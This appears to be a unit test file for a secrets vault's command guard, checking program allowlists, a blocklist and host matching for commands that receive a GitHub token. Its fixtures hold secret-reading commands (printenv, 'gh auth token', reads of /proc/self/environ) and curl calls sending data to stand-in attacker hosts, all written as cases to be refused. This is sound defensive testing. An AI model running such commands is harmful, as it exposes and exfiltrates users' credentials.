import { describe, expect, it } from 'bun:test';
import { VaultEntryId } from '@taube-bot/shared/contracts';
import { VAULT_ERROR } from '@taube-bot/vault/contracts';
import { ReleasedValue } from '../crypto/released-value';
import type { ReleasedSecret } from '../release';
import { hostsMatch, isBlocked, isProgramAllowed, programName, refusalOf } from './command-checks';

function secret(programs: string[], host: string | null = 'github.com'): ReleasedSecret {
  return {
    ref: { entry: 'github', field: 'pat' },
    entryId: VaultEntryId.parse('entry-1'),
    programs,
    host,
    outputMode: 'masked',
    value: new ReleasedValue('synthetic'),
  };
}

const GITHUB = [secret(['gh', 'git', 'curl', 'deploy.sh'])];

describe('program list (spec §5.3 step 2)', () => {
  it('§5.3: the base name of argv[0] must be on the list', () => {
    expect(isProgramAllowed(['gh', 'pr', 'list'], GITHUB)).toBe(true);
    expect(isProgramAllowed(['/usr/bin/git', 'push'], GITHUB)).toBe(true);
    expect(isProgramAllowed(['./deploy.sh'], GITHUB)).toBe(true);
    expect(isProgramAllowed(['sh', '-c', 'echo $GH_TOKEN'], GITHUB)).toBe(false);
    expect(isProgramAllowed(['python3', '-c', 'print(1)'], GITHUB)).toBe(false);
  });

  it('§5.3: names that only look like an allowed program do not match', () => {
    for (const program of ['gh/', '/usr/bin/', 'GH', 'gh ', 'gh.exe', '..', '/tmp/.']) {
      expect(isProgramAllowed([program], GITHUB)).toBe(false);
    }
    expect(programName('/usr/local/bin/gh')).toBe('gh');
  });

  it('§5.3: with values of several entries, every entry must allow the program', () => {
    const both = [...GITHUB, secret(['curl'])];

    expect(isProgramAllowed(['curl', 'https://github.com'], both)).toBe(true);
    expect(isProgramAllowed(['gh', 'pr', 'list'], both)).toBe(false);
  });

  it('§5.2: a shell is allowed only when the user put it on the list', () => {
    expect(isProgramAllowed(['bash', '-c', 'true'], [secret(['bash'])])).toBe(true);
  });
});

describe('blocklist (spec §5.3)', () => {
  it('§5.3: printenv, env, set, gh auth token and gh auth status --show-token are blocked', () => {
    const blocked = [
      ['printenv'],
      ['/usr/bin/env'],
      ['set'],
      ['gh', 'auth', 'token'],
      ['gh', 'auth', 'token', '--hostname', 'github.com'],
      ['gh', 'auth', 'status', '--show-token'],
      ['gh', 'auth', 'status', '-t'],
    ];

    for (const argv of blocked) expect(isBlocked(argv, '/workspace')).toBe(true);
  });

  it('§5.3: an argument with /proc/ is blocked, also behind an option or from a cwd in /proc', () => {
    expect(isBlocked(['cat', '/proc/self/environ'], '/workspace')).toBe(true);
    expect(isBlocked(['curl', '--data-binary', '@/proc/1/environ'], '/workspace')).toBe(true);
    expect(isBlocked(['cat', 'environ'], '/proc/self')).toBe(true);
  });

  it('§5.3: ordinary gh commands pass the blocklist', () => {
    expect(isBlocked(['gh', 'auth', 'status'], '/workspace')).toBe(false);
    expect(isBlocked(['gh', 'pr', 'list', '--search', 'token'], '/workspace')).toBe(false);
    expect(isBlocked(['cat', 'processes.txt'], '/processes')).toBe(false);
  });
});

describe('host of the entry (spec §5.2)', () => {
  it('§5.2: a URL argument must name the entry host or a subdomain of it', () => {
    expect(hostsMatch(['curl', 'https://api.github.com/user'], GITHUB)).toBe(true);
    expect(hostsMatch(['git', 'push', 'git@github.com:synthetic/repo.git'], GITHUB)).toBe(true);
    expect(hostsMatch(['gh', 'pr', 'list'], GITHUB)).toBe(true);
  });

  it('§5.2: a URL of another host is refused, also when it only starts like the entry host', () => {
    const others = [
      ['curl', 'https://attacker.test/collect'],
      ['curl', 'https://github.com.attacker.test/'],
      ['curl', '--url=http://attacker.test'],
      ['curl', '-H', 'Referer: https://attacker.test'],
      ['git', 'push', 'git@attacker.test:repo.git'],
      ['curl', 'https://user@attacker.test@'],
    ];

    for (const argv of others) expect(hostsMatch(argv, GITHUB)).toBe(false);
  });

  it('§5.2: an entry without host restricts no URL', () => {
    expect(hostsMatch(['curl', 'https://example.test'], [secret(['curl'], null)])).toBe(true);
  });

  it('§5.3: the first broken rule is the reason', () => {
    const command = { argv: ['printenv'], cwd: '/workspace' };

    expect(refusalOf(command, GITHUB)).toBe(VAULT_ERROR.commandBlocked);
    expect(refusalOf({ ...command, argv: ['node'] }, GITHUB)).toBe(VAULT_ERROR.programNotAllowed);
    expect(refusalOf({ ...command, argv: ['curl', 'https://attacker.test'] }, GITHUB)).toBe(
      VAULT_ERROR.hostNotAllowed,
    );
    expect(refusalOf({ ...command, argv: ['gh', 'pr', 'list'] }, GITHUB)).toBeUndefined();
  });
});
